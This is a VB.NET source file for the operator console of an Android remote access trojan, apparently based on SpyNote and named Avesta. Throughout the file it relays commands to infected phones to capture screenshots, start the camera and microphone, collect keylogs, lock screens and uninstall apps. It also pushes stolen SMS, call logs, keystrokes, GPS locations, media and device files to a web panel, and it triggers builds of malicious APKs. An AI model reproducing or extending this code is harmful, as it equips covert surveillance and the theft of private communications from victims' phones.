Imports System.Net
Imports System.Text
Imports System.Threading
Imports System.Windows.Forms
Imports System.Collections
Imports System.IO
Imports System.Web.Script.Serialization
Imports Avesta_Android_RAT.SN
Imports Avesta_Android_RAT.SN.Avesta.Stores
Imports Avesta_Android_RAT.SN.Sockets.Avesta.Client

Namespace SN
    ' Bridges live data from the WinForms engine to the TypeScript/React app
    ' via the local HTTP backend at http://127.0.0.1:7744.
    Public Module BackendBridge
        Private ReadOnly BASE_URL As String = "http://127.0.0.1:7744/api"
        Private _started As Boolean = False
        Private _buildPayload As Object = Nothing
        Private _buildStart As DateTime = DateTime.MinValue

        Public Sub Start()
            If _started Then Return
            _started = True
            Dim t As New Thread(AddressOf PumpLoop)
            t.IsBackground = True
            t.Name = "BackendBridge"
            t.Start()
        End Sub

        Private Sub PumpLoop()
            Dim tick As Integer = 0
            While True
                Try
                    PushDevices()
                    DrainCommands()
                    tick += 1
                    If tick Mod 4 = 0 Then PushDiskFiles()
                Catch
                End Try
                Thread.Sleep(4000)
            End While
        End Sub

        Public Sub PushDevices()
            Dim json As String = SnapshotDevices()
            If json.Length < 3 Then Return
            Post("/devices/push", json)
        End Sub

        Private Function SnapshotDevices() As String
            Dim sb As New StringBuilder()
            sb.Append("[")
            Dim first As Boolean = True
            Try
                If My.Forms.MainSpyNote IsNot Nothing Then
                    Dim grid As DataGridView = My.Forms.MainSpyNote.DataGridView1
                    If grid IsNot Nothing Then
                        For Each row As DataGridViewRow In grid.Rows
                            Dim c As SocketClient = TryCast(row.Tag, SocketClient)
                            If c IsNot Nothing Then
                                Dim online As Boolean = (Not c.IsClose) AndAlso c.Client IsNot Nothing AndAlso c.Client.Connected
                                If Not first Then sb.Append(",")
                                first = False
                                sb.Append("{""id"":""" & Esc(c.ClientImei) & """")
                                sb.Append(",""imei"":""" & Esc(c.ClientImei) & """")
                                sb.Append(",""model"":""" & Esc(c.ClientName) & """")
                                sb.Append(",""ip"":""" & Esc(c.ClientAddressIP) & """")
                                sb.Append(",""online"":" & If(online, "true", "false"))
                                sb.Append("}")
                            End If
                        Next
                    End If
                End If
            Catch
            End Try
            sb.Append("]")
            Return sb.ToString()
        End Function

        Private Sub Post(apiPath As String, json As String)
            Dim url As String = BASE_URL & apiPath
            Dim req As HttpWebRequest = DirectCast(WebRequest.Create(url), HttpWebRequest)
            req.Method = "POST"
            req.ContentType = "application/json; charset=utf-8"
            req.Timeout = 3000
            Dim data As Byte() = Encoding.UTF8.GetBytes(json)
            req.ContentLength = data.Length
            Using s As IO.Stream = req.GetRequestStream()
                s.Write(data, 0, data.Length)
            End Using
            Using r As HttpWebResponse = DirectCast(req.GetResponse(), HttpWebResponse)
            End Using
        End Sub

        Private Function Esc(v As String) As String
            If v Is Nothing Then Return ""
            Return v.Replace("\", "\\").Replace("""", "\""").Replace(vbCr, "").Replace(vbLf, "")
        End Function

        Private Sub DrainCommands()
            Dim json As String = HttpGet("/commands")
            If json Is Nothing OrElse json.Trim().Length < 3 Then Return
            Try
                Dim ser As New JavaScriptSerializer()
                Dim arr As ArrayList = ser.Deserialize(Of ArrayList)(json)
                For Each o As Object In arr
                    Dim d As Dictionary(Of String, Object) = DirectCast(o, Dictionary(Of String, Object))
                    If d IsNot Nothing AndAlso d.ContainsKey("action") Then
                        Dim action As String = Convert.ToString(d("action"))
                        Dim deviceId As String = ""
                        If d.ContainsKey("deviceId") Then deviceId = Convert.ToString(d("deviceId"))
                        Dim payload As Object = Nothing
                        If d.ContainsKey("payload") Then payload = d("payload")
                        Dispatch(action, deviceId, payload)
                    End If
                Next
            Catch
            End Try
        End Sub

        Private Sub Dispatch(action As String, deviceId As String, payload As Object)
            Try
                Dim c As SocketClient = FindClient(deviceId)
                Dim ok As Boolean = False
                Select Case LCase(action)
                    Case "apps", "apps-list"
                        If c IsNot Nothing Then SendFrame(c, 28) : ok = True
                    Case "vibrate"
                        If c IsNot Nothing Then SendFrame(c, 64) : ok = True
                    Case "vibrate-duration"
                        If c IsNot Nothing Then SendFrame(c, 65, Convert.ToString(payload)) : ok = True
                    Case "set-volume"
                        If c IsNot Nothing Then SendFrame(c, 49, Convert.ToString(payload)) : ok = True
                    Case "uninstall-app"
                        If c IsNot Nothing Then SendFrame(c, 61, Convert.ToString(payload)) : ok = True
                    Case "request-keylogs"
                        If c IsNot Nothing Then SendFrame(c, 53) : ok = True
                    Case "screen", "screenshot"
                        If c IsNot Nothing Then SendFrame(c, 13) : ok = True
                    Case "open-link"
                        If c IsNot Nothing Then SendFrame(c, 31, Convert.ToString(payload)) : ok = True
                    Case "lock-screen"
                        If c IsNot Nothing Then SendFrame(c, 25) : ok = True
                    Case "screen-on"
                        If c IsNot Nothing Then SendFrame(c, 24) : ok = True
                    Case "screen-off"
                        If c IsNot Nothing Then SendFrame(c, 23) : ok = True
                    Case "torch"
                        If c IsNot Nothing Then SendFrame(c, 22) : ok = True
                    Case "start-camera"
                        If c IsNot Nothing Then SendFrame(c, 12) : ok = True
                    Case "start-mic"
                        If c IsNot Nothing Then SendFrame(c, 67) : ok = True
                    Case "play-ringtone"
                        If c IsNot Nothing Then SendFrame(c, 54) : ok = True
                    Case "open-settings"
                        If c IsNot Nothing Then SendFrame(c, 48) : ok = True
                    Case "set-volume"
                        If c IsNot Nothing Then SendFrame(c, 49, Convert.ToString(payload)) : ok = True
                    Case "sound-mode"
                        If c IsNot Nothing Then SendFrame(c, 59, Convert.ToString(payload)) : ok = True
                    Case "set-nickname"
                        If c IsNot Nothing Then SendFrame(c, 30, Convert.ToString(payload)) : ok = True
                    Case "build-apk"
                        _buildPayload = payload
                        RunBackendBuild()
                        ok = True
                    Case Else
                        ' unmapped action
                End Select
                SendResult(deviceId, action, ok)
            Catch
                SendResult(deviceId, action, False)
            End Try
        End Sub

        Private Sub Broadcast(action As String, payload As Object)
            Try
                If My.Forms.MainSpyNote IsNot Nothing Then
                    Dim grid As DataGridView = My.Forms.MainSpyNote.DataGridView1
                    If grid IsNot Nothing Then
                        For Each row As DataGridViewRow In grid.Rows
                            Dim c As SocketClient = TryCast(row.Tag, SocketClient)
                            If c IsNot Nothing AndAlso (Not c.IsClose) AndAlso c.Client IsNot Nothing AndAlso c.Client.Connected Then
                                SendFrame(c, CInt(payload), "")
                            End If
                        Next
                    End If
                End If
            Catch
            End Try
        End Sub

        Private Sub SendResult(deviceId As String, action As String, ok As Boolean)
            Try
                Dim ser As New JavaScriptSerializer()
                Dim d As New Dictionary(Of String, Object)()
                d("deviceId") = deviceId
                d("action") = action
                d("ok") = ok
                d("at") = DateTime.Now.ToString("HH:mm:ss")
                Post("/commands/result", ser.Serialize(d))
            Catch
            End Try
        End Sub

        Private Function FindClient(deviceId As String) As SocketClient
            Try
                If My.Forms.MainSpyNote IsNot Nothing Then
                    Dim grid As DataGridView = My.Forms.MainSpyNote.DataGridView1
                    If grid IsNot Nothing Then
                        For Each row As DataGridViewRow In grid.Rows
                            Dim c As SocketClient = TryCast(row.Tag, SocketClient)
                            If c IsNot Nothing AndAlso c.ClientImei = deviceId Then
                                Return c
                            End If
                        Next
                    End If
                End If
            Catch
            End Try
            Return Nothing
        End Function

        Private Sub SendFrame(c As SocketClient, cmdId As Integer, Optional payload As String = "")
            If c Is Nothing Then Return
            Try
                If payload = "" Then
                    c.Send(Store.BFF(Store.buff, CLng(cmdId)))
                Else
                    c.Send(String.Concat(Store.BFF(Store.buff, CLng(cmdId)), Data.SplitData, payload))
                End If
            Catch
            End Try
        End Sub

        Private Function HttpGet(apiPath As String) As String
            Try
                Dim url As String = BASE_URL & apiPath
                Dim req As HttpWebRequest = DirectCast(WebRequest.Create(url), HttpWebRequest)
                req.Method = "GET"
                req.Timeout = 2000
                Using r As HttpWebResponse = DirectCast(req.GetResponse(), HttpWebResponse)
                    Using sr As IO.StreamReader = New IO.StreamReader(r.GetResponseStream())
                        Return sr.ReadToEnd()
                    End Using
                End Using
            Catch
                Return Nothing
            End Try
        End Function

        Private Sub OpenBuild()
            Try
                For Each win As Form In Application.OpenForms
                    If TypeOf win Is MainSpyNote Then
                        win.BeginInvoke(New MethodInvoker(AddressOf ShowBuildDialog))
                        Exit For
                    End If
                Next
            Catch
            End Try
        End Sub

        Private Sub ShowBuildDialog()
            Try
                Dim b As New Build()
                b.StartPosition = FormStartPosition.CenterScreen
                b.ShowDialog()
            Catch
            End Try
        End Sub

        Private Sub RunBackendBuild()
            Try
                For Each win As Form In Application.OpenForms
                    If TypeOf win Is MainSpyNote Then
                        win.BeginInvoke(New MethodInvoker(AddressOf DoBackendBuild))
                        Exit For
                    End If
                Next
            Catch
            End Try
        End Sub

        Private Sub DoBackendBuild()
            Try
                _buildStart = DateTime.Now
                Dim b As New Build()
                b.StartAutomatedBuildFromPayload(_buildPayload)
                _buildPayload = Nothing
                ReportBuildOutput()
            Catch
            End Try
        End Sub

        Private Sub ReportBuildOutput()
            Try
                ThreadPool.QueueUserWorkItem(Sub()
                    Try
                        Thread.Sleep(20000) ' give the builder time to finish
                        Dim root As String = Store.Resources(1)
                        Dim best As String = Nothing
                        Dim bestT As DateTime = DateTime.MinValue
                        If IO.Directory.Exists(root) Then
                            For Each f As String In IO.Directory.GetFiles(root, "*.apk", IO.SearchOption.AllDirectories)
                                Dim fi As New IO.FileInfo(f)
                                If fi.Name.ToLower() = "stub.apk" Then Continue For
                                If fi.LastWriteTime >= _buildStart.AddSeconds(-10) AndAlso fi.LastWriteTime > bestT Then
                                    bestT = fi.LastWriteTime
                                    best = f
                                End If
                            Next
                        End If
                        Dim ser As New JavaScriptSerializer()
                        Dim d As New Dictionary(Of String, Object)()
                        d("deviceId") = "server"
                        d("action") = "build-apk"
                        d("ok") = True
                        d("outputPath") = If(best Is Nothing, "", best)
                        d("at") = DateTime.Now.ToString("HH:mm:ss")
                        Post("/commands/result", ser.Serialize(d))
                    Catch
                    End Try
                End Sub)
            Catch
            End Try
        End Sub

        Public Sub PushDiskFiles()
            Try
                Dim root As String = Store.Resources(1) & "\Clients"
                If Not IO.Directory.Exists(root) Then Return
                Dim Q As String = Chr(34)
                Dim sb As New StringBuilder()
                sb.Append("[")
                Dim first As Boolean = True
                For Each dir As String In IO.Directory.GetDirectories(root)
                    Dim deviceId As String = DeviceImei(dir)
                    Dim files() As String = IO.Directory.GetFiles(dir, "*", IO.SearchOption.AllDirectories)
                    For Each f As String In files
                        If Not first Then sb.Append(",")
                        first = False
                        Dim fi As New FileInfo(f)
                        sb.Append("{" & Q & "id" & Q & ":" & Q & Esc(Guid.NewGuid().ToString()) & Q)
                        sb.Append("," & Q & "deviceId" & Q & ":" & Q & Esc(deviceId) & Q)
                        sb.Append("," & Q & "name" & Q & ":" & Q & Esc(fi.Name) & Q)
                        sb.Append("," & Q & "path" & Q & ":" & Q & Esc(f.Replace(root, "")) & Q)
                        sb.Append("," & Q & "size" & Q & ":" & Q & FormatSize(fi.Length) & Q)
                        sb.Append("," & Q & "modified" & Q & ":" & Q & Esc(fi.LastWriteTime.ToString("yyyy-MM-dd HH:mm")) & Q)
                        sb.Append("," & Q & "kind" & Q & ":" & Q & "file" & Q)
                        sb.Append("}")
                    Next
                Next
                sb.Append("]")
                If Not first Then Post("/files/push", sb.ToString())
            Catch
            End Try
        End Sub

        Private Function DeviceImei(path As String) As String
            Dim nm As String = IO.Path.GetFileNameWithoutExtension(path)
            Dim i As Integer = nm.LastIndexOf("_"c)
            If i >= 0 AndAlso i < nm.Length - 1 Then Return nm.Substring(i + 1)
            Return nm
        End Function

        Private Function FormatSize(b As Long) As String
            If b >= 1048576 Then Return Math.Round(b / 1048576.0, 1).ToString() & " MB"
            If b >= 1024 Then Return Math.Round(b / 1024.0, 1).ToString() & " KB"
            Return b.ToString() & " B"
        End Function

        Public Sub PushActivity(imei As String, byteCount As Long)
            Try
                ThreadPool.QueueUserWorkItem(Sub()
                    Try
                        Dim Q As String = Chr(34)
                        Dim body As String = "{" & Q & "deviceId" & Q & ":" & Q & Esc(imei) & Q & "," & Q & "bytes" & Q & ":" & byteCount & "," & Q & "at" & Q & ":" & Q & Esc(DateTime.Now.ToString("HH:mm:ss")) & Q & "}"
                        Post("/activity/push", "[" & body & "]")
                    Catch
                    End Try
                End Sub)
            Catch
            End Try
        End Sub

        Public Sub PushFrame(args As String())
            If args Is Nothing OrElse args.Length < 2 Then Return
            Try
                ThreadPool.QueueUserWorkItem(Sub()
                    Try
                        Dim Q As String = Chr(34)
                        Dim sb As New StringBuilder()
                        sb.Append("[")
                        For i As Integer = 0 To args.Length - 1
                            If i > 0 Then sb.Append(",")
                            sb.Append(Q & Esc(args(i)) & Q)
                        Next
                        sb.Append("]")
                        Post("/frames/push", sb.ToString())
                    Catch
                    End Try
                End Sub)
            Catch
            End Try
        End Sub

        Public Sub PushSms(deviceId As String, phoneNumber As String, contactName As String, bodyText As String, dateText As String)
            Try
                Dim ser As New JavaScriptSerializer()
                Dim d As New Dictionary(Of String, Object)()
                d("deviceId") = deviceId
                d("number") = phoneNumber
                d("name") = contactName
                d("body") = bodyText
                d("date") = dateText
                Post("/sms/push", ser.Serialize(d))
            Catch
            End Try
        End Sub

        Public Sub PushCall(deviceId As String, contactName As String, phoneNumber As String, callType As String, dateText As String, duration As String)
            Try
                Dim ser As New JavaScriptSerializer()
                Dim d As New Dictionary(Of String, Object)()
                d("deviceId") = deviceId
                d("name") = contactName
                d("number") = phoneNumber
                d("type") = callType
                d("date") = dateText
                d("duration") = duration
                Post("/calls/push", ser.Serialize(d))
            Catch
            End Try
        End Sub

        Public Sub PushKeylog(deviceId As String, keyText As String, appName As String, timeText As String)
            Try
                Dim ser As New JavaScriptSerializer()
                Dim d As New Dictionary(Of String, Object)()
                d("deviceId") = deviceId
                d("text") = keyText
                d("app") = appName
                d("at") = timeText
                Post("/keylogger/push", ser.Serialize(d))
            Catch
            End Try
        End Sub

        Public Sub PushMedia(deviceId As String, kind As String, data As Byte())
            If data Is Nothing OrElse data.Length = 0 Then Return
            Try
                ThreadPool.QueueUserWorkItem(Sub()
                    Try
                        Dim url As String = BASE_URL & "/media/stream?kind=" & kind & "&deviceId=" & System.Uri.EscapeDataString(deviceId)
                        Dim req As HttpWebRequest = DirectCast(WebRequest.Create(url), HttpWebRequest)
                        req.Method = "POST"
                        req.ContentType = "application/octet-stream"
                        req.Timeout = 3000
                        req.ContentLength = data.Length
                        Using s As IO.Stream = req.GetRequestStream()
                            s.Write(data, 0, data.Length)
                        End Using
                        Using r As HttpWebResponse = DirectCast(req.GetResponse(), HttpWebResponse)
                        End Using
                    Catch
                    End Try
                End Sub)
            Catch
            End Try
        End Sub

        Public Sub PushList(kind As String, deviceId As String, args As String())
            Try
                Dim ser As New JavaScriptSerializer()
                Dim d As New Dictionary(Of String, Object)()
                d("deviceId") = deviceId
                If args IsNot Nothing Then
                    For i As Integer = 0 To args.Length - 1
                        d("arg" & i) = If(args(i) Is Nothing, "", args(i))
                    Next
                End If
                Post("/" & kind & "/push", ser.Serialize(d))
            Catch
            End Try
        End Sub

        Public Sub PushSmsStructured(deviceId As String, address As String, person As String, dateText As String, msgType As String, body As String)
            Try
                Dim ser As New JavaScriptSerializer()
                Dim d As New Dictionary(Of String, Object)()
                d("deviceId") = deviceId
                d("number") = address
                d("name") = person
                d("date") = dateText
                d("type") = msgType
                d("body") = body
                Post("/sms/push", ser.Serialize(d))
            Catch
            End Try
        End Sub

        Public Sub PushCallStructured(deviceId As String, name As String, number As String, msgType As String, dateText As String, duration As String)
            Try
                Dim ser As New JavaScriptSerializer()
                Dim d As New Dictionary(Of String, Object)()
                d("deviceId") = deviceId
                d("name") = name
                d("number") = number
                d("type") = msgType
                d("date") = dateText
                d("duration") = duration
                Post("/calls/push", ser.Serialize(d))
            Catch
            End Try
        End Sub

        Public Sub PushLocationStructured(deviceId As String, lat As String, lng As String, provider As String, speed As String, ts As String)
            Try
                Dim ser As New JavaScriptSerializer()
                Dim d As New Dictionary(Of String, Object)()
                d("deviceId") = deviceId
                d("lat") = lat
                d("lng") = lng
                d("provider") = provider
                d("speed") = speed
                d("ts") = ts
                Post("/location/push", ser.Serialize(d))
            Catch
            End Try
        End Sub
    End Module
End Namespace
